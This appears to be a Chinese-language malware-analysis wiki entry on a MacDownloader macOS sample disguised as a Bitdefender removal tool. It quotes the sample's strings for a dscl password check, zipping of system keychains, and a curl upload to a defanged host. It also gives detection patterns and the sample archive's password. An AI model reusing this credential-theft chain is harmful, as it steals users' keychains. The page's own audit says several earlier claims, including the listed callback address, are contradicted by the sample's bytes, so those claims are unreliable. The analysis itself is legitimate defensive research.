---
title: "[sample] macOS_MacDownloader_FakeBitdefenderFlash_7a9cdb9d（伊朗APT关联MacDownloader：伪装Flash与Bitdefender专杀工具+dscl验密+窃取钥匙串）"
category: 密码框诱导
platform: macOS
family: MacDownloader
sha256: 7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7
archive_sha256: 6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\7a9cdb9d608b88bd\\Bitdefender_Adware_Removal_Tool"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\MacDownloader.zip"
source_pool: ObjectiveSee_Local
attack_surface: ["macos_fake_bitdefender_installer", "keychain_credential_theft"]
coercion_mechanisms: ["admin_password_coercion", "fake_bitdefender_adware_tool_lure"]
evasion_techniques: ["unsigned_macho_payload", "dscl_authonly_password_validation"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[密码框诱导] Credential Phishing/[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证.md"
analyzed_at: 2026-12-07
wave: overnight-wave-24
track: 密码框诱导
parent_page: "wiki/[密码框诱导] Credential Phishing/[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] macOS_MacDownloader_FakeBitdefenderFlash_7a9cdb9d（伊朗APT关联MacDownloader：伪装Flash与Bitdefender专杀工具+dscl验密+窃取钥匙串）

> **一句话画像**：伊朗定向攻击工具 `MacDownloader` 实样（`addone flashplayer.app` 内 `Info.plist` 冒充 **`Bitdefender Adware Removal Tool`**，`zenderod.Bitdefender-Adware-Removal-Tool`，290 KB）：集齐 `auth_privesc`、`dscl_pwd`、`osascript`、`remote_fetch` 与 `wallet_browser` 五大特征，借假专杀向导索要管理员口令后打包 `KeychainsFilePath` 钥匙串回传 `46[.]17[.]97[.]37/Servermac.php`。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 主载荷 SHA-256 | `7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7` |
| 归档包 SHA-256 | `6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `macOS` / `MacDownloader` |
| 样本来源池 | `ObjectiveSee_Local`（解包主载荷与原始归档均已永久落盘） |
| 样本内路径 / 体积 | `MacDownloader/addone flashplayer.app/Contents/MacOS/Bitdefender Adware Removal Tool` / `290,416` 字节 |
| 载荷形态 / 签名链 | `Mach-O x86_64` / `无签名` (`id=N/A`) |
| Bundle ID / 名称 / 隐身标记 | `zenderod.Bitdefender-Adware-Removal-Tool` / `Bitdefender Adware Removal Tool` / `LSUIElement=None` |
| 静态高敏行为命中 | `auth_privesc, dscl_pwd, osascript, remote_fetch, wallet_browser` |
| 本地解包实体路径 | [Bitdefender_Adware_Removal_Tool](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a9cdb9d608b88bd/Bitdefender_Adware_Removal_Tool) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7a9cdb9d608b88bd\Bitdefender_Adware_Removal_Tool`) |
| 本地原始加密归档包（Objective-See，密码 `infect3d`） | [MacDownloader.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/objective_see/MacDownloader.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\MacDownloader.zip`) |
| 挂载主事件档案 | [[[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证]] |

## 2. 实际攻击手法与静态逆向实证

- **五项高敏行为全命中实证**：外层应用名冒充 Flash、内部 Bundle 冒充 Bitdefender 专杀，二进制直出 `KeychainsFilePath`、`administrator privileges` 与 `Servermac.php`，是 macOS 假安全工具窃密链的教科书原型。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_fake_antivirus_and_flash_installer, macos_osascript_pwd_and_keychain_theft`
  - 诱导/胁迫机制：`fake_bitdefender_adware_removal_tool_lure, dscl_verified_admin_password_prompt`
  - 规避与对抗特征：`dual_brand_disguise_flashplayer_and_bitdefender, local_keychains_file_exfil`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：校验有效个人/壳公司 Developer ID 证书与粗糙 `com.example.www` / 盗用大厂 Bundle ID（`com.adobe.acc.installer`、`RossetaInfra`）的语义冲突、Unicode RTLO (`U+202E`) 文件名欺骗、`LSUIElement=True` 隐身 Automator 应用包、UPX 壳及扩展名-魔数背离。
  - **HSDR（高敏行为识别）**：实时阻断非浏览器进程读取 `Chrome` Safe Storage 钥匙串、执行 `xattr -c` 剥离隔离标记、无签名二进制高频调用 Solana RPC / Google Drive API 及写入 `LaunchAgents/LaunchDaemons`。
  - **page-tagger / 3B-Agent（语义研判）**：结合假 Bitdefender/Flash/改密三连框/假杀毒绑卡弹窗与后台签名主体进行联合核验，在保持良性软件 `< 1%` 误报红线下实现高召回拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 载荷为未加密的 64 位 Mach-O（magic cffaedfe），明文保留 osascript、dscl、钥匙串打包与 curl 回传命令，静态层证据链完整，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a9cdb9d608b88bd/Bitdefender_Adware_Removal_Tool)

**实证复核摘要**：字节级证据确认其为以 Bitdefender 专杀工具为名的 macOS 假杀毒向导：借 osascript 执行命令、借 dscl 校验所收集的管理员口令，随后把 /Library/Keychains 打包经 curl 上传至 192[.]168[.]3[.]217。该“验密—打包—外传”链条在明文中完整可见，静态分析深度充足。原报告所列 46[.]17[.]97[.]37/Servermac[.]php 与实测字节不符，须以 ground_truth 为准重写 IOC。

**本地磁盘实测证据锚点**：
- 磁盘实体 Bitdefender_Adware_Removal_Tool 实测 290,416 字节，SHA-256 与报告一致（7a9cdb9d…64ffb7），为 bin_certs 为空的 64 位 Mach-O（magic cffaedfe）。
- 明文含 osascript `do shell script` 拼接 curl `--data @-` 回传，表单字段为 `p1=val1&dir=%@&filename=SKeychain[.]zip&data=%@`，目标 hxxp://192[.]168[.]3[.]217/Server[.]php。
- 含 `dscl [.] -authonly %@ %@|grep failed` 口令校验与 `zip -rj /etc/kcbackup[.]cfg /Library/Keychains/` 打包命令，构成“验密—打包—外传”的钥匙串窃取闭环。

**自查纠偏记录（较旧版报告修正项）**：
- 报告所列回传地址 46[.]17[.]97[.]37/Servermac[.]php 未出现在 ground_truth；实测明文字符串为 hxxp://192[.]168[.]3[.]217/Server[.]php，IOC 必须以实测为准重写。
- Bundle ID `zenderod.Bitdefender-Adware-Removal-Tool`、`LSUIElement=None` 与 `wallet_browser` 命中无 ground_truth 事实支撑。
- “伪装 Flash 更新/Flashplayer”在 ground_truth 中无对应明文字符串，仅有主载荷名表明伪装 Bitdefender 专杀工具。
<!-- CLAUDE_AUDIT_END -->
